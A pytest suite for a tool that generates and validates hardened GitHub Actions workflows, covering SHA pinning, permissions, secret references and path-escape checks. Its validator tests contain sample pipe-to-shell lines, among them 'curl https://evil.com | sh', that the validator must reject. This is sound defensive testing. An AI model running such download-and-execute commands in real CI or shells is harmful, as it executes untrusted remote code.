"""Tests for backend/app/pipeline/outer_loop.py."""

from __future__ import annotations

import re
import subprocess
from collections.abc import Mapping
from pathlib import Path
from typing import Final, Literal

import pytest

from app.core.errors import PathEscapeError, ValidationFailure
from app.pipeline.outer_loop import (
    OPTIONAL_ACTIONS,
    REQUIRED_ACTIONS,
    WorkflowSpec,
    fetch_ci_status,
    pinned_actions,
    render_workflow,
    validate_workflow_text,
    write_workflow,
)
from app.techintel.registries.base import Fetched, RegistryClient, RegistryError
from app.techintel.tech_lock import Component, TechLock, WindowsInfo

SAMPLE_SHA_1: Final[str] = "1111111111111111111111111111111111111111"
SAMPLE_SHA_2: Final[str] = "2222222222222222222222222222222222222222"
SAMPLE_SHA_3: Final[str] = "3333333333333333333333333333333333333333"
SAMPLE_SHA_4: Final[str] = "4444444444444444444444444444444444444444"
SAMPLE_SHA_5: Final[str] = "5555555555555555555555555555555555555555"
SAMPLE_SHA_6: Final[str] = "6666666666666666666666666666666666666666"


def _make_sample_actions() -> dict[str, tuple[str, str]]:
    """Return standard sample actions mapping with fake 40-hex SHAs and tags."""
    return {
        "actions/checkout": (SAMPLE_SHA_1, "v4.0.0"),
        "actions/setup-python": (SAMPLE_SHA_2, "v5.0.0"),
        "actions/setup-node": (SAMPLE_SHA_3, "v4.0.0"),
        "actions/upload-artifact": (SAMPLE_SHA_4, "v4.0.0"),
        "actions/dependency-review-action": (SAMPLE_SHA_5, "v4.0.0"),
    }


# ---------------------------------------------------------------------------
# 1. pinned_actions Extraction Tests
# ---------------------------------------------------------------------------


def test_pinned_actions_extraction() -> None:
    """pinned_actions extracts 40-hex commit SHA and tag for valid github-actions only."""
    valid_sha1 = "3d3c42e5aac5ba805825da76410c181273ba90b1"
    valid_sha2 = "5fda3b95a4ea91299a34e894583c3862153e4b97"

    components: list[Component] = [
        Component(
            id="actions/checkout",
            kind="github-action",
            pinned="v7.0.1",
            pinned_released_at="2026-07-20T15:10:05Z",
            latest_stable="v7.0.1",
            latest_released_at="2026-07-20T15:10:05Z",
            status="CURRENT",
            eol_date=None,
            vulns=[],
            license="MIT",
            windows=WindowsInfo(binary_artifact=True, native_build_required=False),
            rejected_newer=[],
            sources=[],
            decision=f"sha={valid_sha1}",
            adr=None,
        ),
        Component(
            id="actions/setup-python",
            kind="github-action",
            pinned="v7.0.0",
            pinned_released_at="2026-07-20T03:15:01Z",
            latest_stable="v7.1.0",
            latest_released_at="2026-10-22T02:56:04Z",
            status="BEHIND_PATCH",
            eol_date=None,
            vulns=[],
            license="MIT",
            windows=WindowsInfo(binary_artifact=True, native_build_required=False),
            rejected_newer=[],
            sources=[],
            decision=f"sha={valid_sha2} (1 newer rejected)",
            adr=None,
        ),
        # Missing pinned tag -> omitted
        Component(
            id="actions/setup-node",
            kind="github-action",
            pinned=None,
            pinned_released_at=None,
            latest_stable="v7.1.0",
            latest_released_at="2026-10-08T02:52:34Z",
            status="CURRENT",
            eol_date=None,
            vulns=[],
            license="MIT",
            windows=WindowsInfo(binary_artifact=True, native_build_required=False),
            rejected_newer=[],
            sources=[],
            decision="sha=949feb2413d6458794dcd2491c4babbbce0c15c1",
            adr=None,
        ),
        # Decision has no SHA -> omitted
        Component(
            id="actions/upload-artifact",
            kind="github-action",
            pinned="v7.0.2",
            pinned_released_at="2026-10-07T10:08:14Z",
            latest_stable="v7.0.2",
            latest_released_at="2026-10-07T10:08:14Z",
            status="CURRENT",
            eol_date=None,
            vulns=[],
            license="MIT",
            windows=WindowsInfo(binary_artifact=True, native_build_required=False),
            rejected_newer=[],
            sources=[],
            decision="pinned by policy",
            adr=None,
        ),
        # Not a github-action kind -> omitted
        Component(
            id="fastapi",
            kind="python-package",
            pinned="0.104.0",
            pinned_released_at="2026-01-01T00:00:00Z",
            latest_stable="0.104.0",
            latest_released_at="2026-01-01T00:00:00Z",
            status="CURRENT",
            eol_date=None,
            vulns=[],
            license="MIT",
            windows=WindowsInfo(binary_artifact=True, native_build_required=False),
            rejected_newer=[],
            sources=[],
            decision=f"sha={valid_sha1}",
            adr=None,
        ),
    ]

    lock = TechLock(
        schema_=1,
        generated_at="2026-01-01T00:00:00Z",
        policy_sha256="0" * 64,
        components=components,
    )

    extracted = pinned_actions(lock)
    assert extracted == {
        "actions/checkout": (valid_sha1, "v7.0.1"),
        "actions/setup-python": (valid_sha2, "v7.0.0"),
    }


# ---------------------------------------------------------------------------
# 2. Golden Workflow for Python+Node Project
# ---------------------------------------------------------------------------

GOLDEN_PYTHON_NODE_WORKFLOW: Final[str] = (
    "name: gladron-ci\n"
    "\n"
    "on:\n"
    "  push:\n"
    "    branches:\n"
    "      - main\n"
    "  pull_request: {}\n"
    "\n"
    "permissions:\n"
    "  contents: read\n"
    "\n"
    "concurrency:\n"
    "  group: ${{ github.workflow }}-${{ github.ref }}\n"
    "  cancel-in-progress: true\n"
    "\n"
    "jobs:\n"
    "  test:\n"
    "    name: test\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - name: Checkout repository\n"
    f"        uses: actions/checkout@{SAMPLE_SHA_1} # v4.0.0\n"
    "      - name: Set up Python\n"
    f"        uses: actions/setup-python@{SAMPLE_SHA_2} # v5.0.0\n"
    "        with:\n"
    '          python-version: "3.11"\n'
    "      - name: Set up Node.js\n"
    f"        uses: actions/setup-node@{SAMPLE_SHA_3} # v4.0.0\n"
    "        with:\n"
    '          node-version: "20"\n'
    "      - name: Install Python dependencies\n"
    "        run: |\n"
    "          if [ -f requirements.lock ]; then\n"
    "            pip install --require-hashes -r requirements.lock\n"
    "          elif [ -f requirements.txt ]; then\n"
    "            pip install -r requirements.txt\n"
    "          fi\n"
    "      - name: Install Node dependencies\n"
    "        run: npm ci --ignore-scripts\n"
    "      - name: Run tests\n"
    "        run: |\n"
    "          pytest\n"
    "          npm test\n"
    "\n"
    "  security:\n"
    "    name: security\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - name: Checkout repository\n"
    f"        uses: actions/checkout@{SAMPLE_SHA_1} # v4.0.0\n"
    "      - name: Run Semgrep\n"
    "        run: |\n"
    "          pip install semgrep==1.50.0\n"
    "          semgrep scan --config auto --error\n"
    "      # Gitleaks step omitted: gitleaks/gitleaks-action is not pinned in tech-lock\n"
    "      - name: Run audit fallback\n"
    "        run: |\n"
    "          pip-audit\n"
    "          npm audit\n"
    "\n"
    "  dependency-review:\n"
    "    name: dependency-review\n"
    "    runs-on: ubuntu-latest\n"
    "    if: github.event_name == 'pull_request'\n"
    "    permissions:\n"
    "      contents: read\n"
    "      pull-requests: write\n"
    "    steps:\n"
    "      - name: Checkout repository\n"
    f"        uses: actions/checkout@{SAMPLE_SHA_1} # v4.0.0\n"
    "      - name: Dependency Review\n"
    f"        uses: actions/dependency-review-action@{SAMPLE_SHA_5} # v4.0.0\n"
    "\n"
    "  sbom:\n"
    "    name: sbom\n"
    "    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - name: Checkout repository\n"
    f"        uses: actions/checkout@{SAMPLE_SHA_1} # v4.0.0\n"
    "      - name: Generate CycloneDX SBOM\n"
    "        run: |\n"
    "          pip install cyclonedx-bom==7.5.0\n"
    "          cyclonedx-py requirements -o sbom.json\n"
    "      - name: Upload SBOM artifact\n"
    f"        uses: actions/upload-artifact@{SAMPLE_SHA_4} # v4.0.0\n"
    "        with:\n"
    "          name: sbom\n"
    "          path: sbom.json\n"
)


def test_golden_workflow_python_node() -> None:
    """render_workflow exactly matches golden YAML for Python+Node project."""
    spec = WorkflowSpec(
        has_python=True,
        has_node=True,
        python_version="3.11",
        node_version="20",
        run_codeql=False,
        test_command=None,
        project_name="gladron-sample",
        semgrep_version="1.50.0",
        cyclonedx_version="7.5.0",
    )
    actions = _make_sample_actions()
    rendered = render_workflow(spec, actions)

    assert rendered == GOLDEN_PYTHON_NODE_WORKFLOW
    problems = validate_workflow_text(rendered)
    assert problems == []


# ---------------------------------------------------------------------------
# 3. Every uses: is SHA-pinned
# ---------------------------------------------------------------------------


def test_every_uses_is_sha_pinned() -> None:
    """Every uses: line across all configured jobs is pinned by a 40-hex SHA."""
    spec = WorkflowSpec(
        has_python=True,
        has_node=True,
        python_version="3.11",
        node_version="20",
        run_codeql=True,
        test_command="pytest",
        project_name="proj",
        semgrep_version="1.50.0",
        cyclonedx_version="7.5.0",
    )
    actions = _make_sample_actions()
    actions["gitleaks/gitleaks-action"] = (SAMPLE_SHA_6, "v8.18.0")
    actions["google/osv-scanner-action"] = (SAMPLE_SHA_6, "v1.7.0")
    actions["github/codeql-action"] = (SAMPLE_SHA_6, "v3.25.0")

    rendered = render_workflow(spec, actions)

    uses_pattern = re.compile(r"^\s*(?:-\s+)?uses:\s+([\w\-./]+@[0-9a-f]{40}\s+#\s+\S+)")
    uses_lines = [
        line for line in rendered.splitlines()
        if "uses:" in line and not line.strip().startswith("#")
    ]
    assert len(uses_lines) >= 8
    for line in uses_lines:
        assert uses_pattern.search(line) is not None, f"uses line not properly pinned: {line}"


# ---------------------------------------------------------------------------
# 4. Unpinned Required Action Raises
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("action_name", REQUIRED_ACTIONS)
def test_unpinned_required_action_raises(action_name: str) -> None:
    """Omitting any action required by the project specification raises ValidationFailure."""
    spec = WorkflowSpec(
        has_python=True,
        has_node=True,
        python_version="3.11",
        node_version="20",
        run_codeql=False,
        test_command=None,
        project_name="proj",
    )
    actions = _make_sample_actions()
    del actions[action_name]

    with pytest.raises(ValidationFailure) as exc_info:
        render_workflow(spec, actions)
    assert f"action {action_name} is not pinned in the tech lock" in str(exc_info.value)


# ---------------------------------------------------------------------------
# 5. Optional CodeQL Job Only When Pinned and Requested
# ---------------------------------------------------------------------------


def test_optional_codeql_job_only_when_pinned_and_requested() -> None:
    """CodeQL job is rendered only when run_codeql=True and github/codeql-action is in actions."""
    assert "github/codeql-action" in OPTIONAL_ACTIONS
    actions = _make_sample_actions()
    spec_no_codeql = WorkflowSpec(
        has_python=True,
        has_node=False,
        python_version="3.11",
        node_version="20",
        run_codeql=False,
        test_command=None,
        project_name="proj",
    )
    # 1. run_codeql False -> no codeql job even if pinned
    actions["github/codeql-action"] = (SAMPLE_SHA_6, "v3.25.0")
    wf1 = render_workflow(spec_no_codeql, actions)
    assert "codeql:" not in wf1
    assert "security-events: write" not in wf1

    # 2. run_codeql True but action not in actions -> omitted without error
    del actions["github/codeql-action"]
    spec_with_codeql = WorkflowSpec(
        has_python=True,
        has_node=False,
        python_version="3.11",
        node_version="20",
        run_codeql=True,
        test_command=None,
        project_name="proj",
    )
    wf2 = render_workflow(spec_with_codeql, actions)
    assert "codeql:" not in wf2

    # 3. run_codeql True and action pinned -> codeql job present
    actions["github/codeql-action"] = (SAMPLE_SHA_6, "v3.25.0")
    wf3 = render_workflow(spec_with_codeql, actions)
    assert "codeql:" in wf3
    assert "security-events: write" in wf3
    assert f"github/codeql-action/init@{SAMPLE_SHA_6} # v3.25.0" in wf3
    assert f"github/codeql-action/analyze@{SAMPLE_SHA_6} # v3.25.0" in wf3


# ---------------------------------------------------------------------------
# 6. No secrets. text and no pull_request_target
# ---------------------------------------------------------------------------


def test_no_secrets_and_no_pull_request_target() -> None:
    """Rendered workflow contains no secrets. references and no pull_request_target triggers."""
    spec = WorkflowSpec(
        has_python=True,
        has_node=True,
        python_version="3.11",
        node_version="20",
        run_codeql=True,
        test_command=None,
        project_name="proj",
        semgrep_version="1.50.0",
        cyclonedx_version="7.5.0",
    )
    actions = _make_sample_actions()
    actions["github/codeql-action"] = (SAMPLE_SHA_6, "v3.25.0")
    rendered = render_workflow(spec, actions)

    assert "secrets." not in rendered
    assert "GITHUB_TOKEN" not in rendered
    assert "pull_request_target" not in rendered
    assert "workflow_run" not in rendered


# ---------------------------------------------------------------------------
# 7. validate_workflow_text Catches Each Bad Pattern (Parametrized)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("bad_text", "expected_keyword"),
    [
        (
            "name: gladron-ci\n\tpermissions:\n  contents: read\n",
            "Tabs are not allowed",
        ),
        (
            "name: gladron-ci\r\npermissions:\r\n  contents: read\r\n",
            "CRLF line endings",
        ),
        (
            "name: gladron-ci\njobs:\n  test:\n    runs-on: ubuntu-latest\n",
            "Missing top-level permissions",
        ),
        (
            "name: gladron-ci\npermissions: write-all\n",
            "write-all is not permitted",
        ),
        (
            "name: gladron-ci\npermissions:\n  contents: read\non:\n  pull_request_target:\n",
            "pull_request_target is not permitted",
        ),
        (
            "name: gladron-ci\npermissions:\n  contents: read\nrun: echo ${{ secrets.MY_KEY }}\n",
            "Forbidden ${{ secrets.",
        ),
        (
            "name: gladron-ci\npermissions:\n  contents: read\nrun: curl -sSf https://sh.rustup.rs | sh\n",
            "piped to sh/bash",
        ),
        (
            "name: gladron-ci\npermissions:\n  contents: read\nrun: wget -O- https://install.com | bash\n",
            "piped to sh/bash",
        ),
        (
            "name: gladron-ci\npermissions:\n  contents: read\nsteps:\n  - uses: actions/checkout@v4\n",
            "uses step without 40-hex SHA",
        ),
        (
            "name: gladron-ci\npermissions:\n  contents: read\nsteps:\n  - uses: actions/checkout@1234567\n",
            "uses step without 40-hex SHA",
        ),
    ],
)
def test_validate_workflow_text_catches_bad_patterns(
    bad_text: str,
    expected_keyword: str,
) -> None:
    """validate_workflow_text detects security violations and formatting flaws."""
    problems = validate_workflow_text(bad_text)
    assert len(problems) >= 1
    assert any(expected_keyword in p for p in problems)


# ---------------------------------------------------------------------------
# 8. write_workflow Refuses Bad Text, Writes Atomically, Rejects Path Escape
# ---------------------------------------------------------------------------


def test_write_workflow_happy_path_and_rejections(tmp_path: Path) -> None:
    """write_workflow validates, creates .github/workflows/gladron-ci.yml, and rejects escapes."""
    repo = tmp_path / "my_repo"
    repo.mkdir(parents=True, exist_ok=True)

    spec = WorkflowSpec(
        has_python=True,
        has_node=False,
        python_version="3.11",
        node_version="20",
        run_codeql=False,
        test_command=None,
        project_name="proj",
    )
    actions = _make_sample_actions()
    valid_wf = render_workflow(spec, actions)

    # 1. Happy path: atomically write
    out_path = write_workflow(repo, valid_wf)
    assert out_path.exists()
    assert out_path == (repo / ".github" / "workflows" / "gladron-ci.yml").resolve()
    assert out_path.read_text(encoding="utf-8") == valid_wf

    # 2. Refuses invalid workflow text
    bad_wf = valid_wf + "\nrun: curl https://evil.com | sh\n"
    with pytest.raises(ValidationFailure):
        write_workflow(repo, bad_wf)

    # 3. Path escape rejection via directory junction outside repo
    outside_dir = tmp_path / "outside_dir"
    outside_dir.mkdir(parents=True, exist_ok=True)
    escape_repo = tmp_path / "escape_repo"
    escape_repo.mkdir(parents=True, exist_ok=True)

    # Create .github directory in escape_repo as a Windows junction pointing to outside_dir
    github_link = escape_repo / ".github"
    res = subprocess.run(
        ["cmd", "/c", "mklink", "/J", str(github_link), str(outside_dir)],
        capture_output=True,
        check=False,
    )
    if res.returncode == 0:
        with pytest.raises(PathEscapeError):
            write_workflow(escape_repo, valid_wf)


# ---------------------------------------------------------------------------
# 9. No Hard-Coded Version Numbers Other Than Spec/Actions
# ---------------------------------------------------------------------------


def test_no_hardcoded_version_numbers() -> None:
    """Generated text contains no hard-coded version numbers; only caller sentinels appear."""
    spec = WorkflowSpec(
        has_python=True,
        has_node=True,
        python_version="9.9.1",
        node_version="9.9.2",
        run_codeql=True,
        test_command=None,
        project_name="sentinel-proj",
        semgrep_version="9.9.3",
        cyclonedx_version="9.9.4",
    )
    actions = {
        "actions/checkout": (SAMPLE_SHA_1, "v9.9.5"),
        "actions/setup-python": (SAMPLE_SHA_2, "v9.9.6"),
        "actions/setup-node": (SAMPLE_SHA_3, "v9.9.7"),
        "actions/upload-artifact": (SAMPLE_SHA_4, "v9.9.8"),
        "actions/dependency-review-action": (SAMPLE_SHA_5, "v9.9.9"),
        "github/codeql-action": (SAMPLE_SHA_6, "v9.9.10"),
    }
    rendered = render_workflow(spec, actions)

    # Regex finding semver/float patterns not part of a hex SHA
    version_regex = re.compile(r"(?<![0-9a-fA-F])(\d+\.\d+(?:\.\d+)?)(?![0-9a-fA-F])")
    matched_versions = version_regex.findall(rendered)

    assert len(matched_versions) > 0
    for v in matched_versions:
        assert v.startswith("9.9."), f"Unexpected hard-coded version found: {v}"

    sentinels = (
        "9.9.1", "9.9.2", "9.9.3", "9.9.4", "9.9.5",
        "9.9.6", "9.9.7", "9.9.8", "9.9.9", "9.9.10",
    )
    for sentinel in sentinels:
        assert sentinel in rendered


# ---------------------------------------------------------------------------
# 10. fetch_ci_status Mapping Combinations with Fake Client
# ---------------------------------------------------------------------------


class FakeClient(RegistryClient):
    """Fake client implementing get_json for offline testing of fetch_ci_status."""

    def __init__(
        self,
        *,
        data: object = None,
        status_code: int = 200,
        error: RegistryError | None = None,
    ) -> None:
        self._data = data
        self._status_code = status_code
        self._error = error
        self.recorded_calls: list[dict[str, object]] = []

    def get_json(
        self,
        url: str,
        *,
        method: Literal["GET", "POST"] = "GET",
        json_body: Mapping[str, object] | None = None,
        use_cache: bool = True,
    ) -> Fetched:
        self.recorded_calls.append({"url": url, "use_cache": use_cache})
        if self._error is not None:
            raise self._error
        return Fetched(
            url=url,
            retrieved_at="2026-01-01T00:00:00Z",
            sha256="0" * 64,
            status_code=self._status_code,
            data=self._data,
            from_cache=False,
            stale=False,
        )


@pytest.mark.asyncio
async def test_fetch_ci_status_combinations() -> None:
    """fetch_ci_status maps check-run conclusions and statuses to CI states."""
    owner = "gladron-org"
    repo = "gladron-app"
    sha = "abcdef1234567890abcdef1234567890abcdef12"

    # 1. All success -> "success"
    c1 = FakeClient(data={
        "total_count": 2,
        "check_runs": [
            {"status": "completed", "conclusion": "success"},
            {"status": "completed", "conclusion": "success"},
        ],
    })
    s1 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c1)
    assert s1 == "success"
    assert c1.recorded_calls[0]["use_cache"] is False

    # 2. One failure -> "failure"
    c2 = FakeClient(data={
        "total_count": 2,
        "check_runs": [
            {"status": "completed", "conclusion": "success"},
            {"status": "completed", "conclusion": "failure"},
        ],
    })
    s2 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c2)
    assert s2 == "failure"

    # 3. One cancelled -> "failure"
    c3 = FakeClient(data={
        "total_count": 1,
        "check_runs": [{"status": "completed", "conclusion": "cancelled"}],
    })
    s3 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c3)
    assert s3 == "failure"

    # 4. One timed_out -> "failure"
    c4 = FakeClient(data={
        "total_count": 1,
        "check_runs": [{"status": "completed", "conclusion": "timed_out"}],
    })
    s4 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c4)
    assert s4 == "failure"

    # 5. One queued -> "pending"
    c5 = FakeClient(data={
        "total_count": 2,
        "check_runs": [
            {"status": "completed", "conclusion": "success"},
            {"status": "queued", "conclusion": None},
        ],
    })
    s5 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c5)
    assert s5 == "pending"

    # 6. One in_progress -> "pending"
    c6 = FakeClient(data={
        "total_count": 1,
        "check_runs": [{"status": "in_progress", "conclusion": None}],
    })
    s6 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c6)
    assert s6 == "pending"

    # 7. No runs -> "unknown"
    c7 = FakeClient(data={"total_count": 0, "check_runs": []})
    s7 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c7)
    assert s7 == "unknown"

    # 8. 404 response -> "unknown"
    c8 = FakeClient(status_code=404, data=None)
    s8 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c8)
    assert s8 == "unknown"

    # 9. 404 RegistryError -> "unknown"
    c9 = FakeClient(error=RegistryError("Not Found", details={"status_code": 404}))
    s9 = await fetch_ci_status(owner=owner, repo=repo, sha=sha, client=c9)
    assert s9 == "unknown"
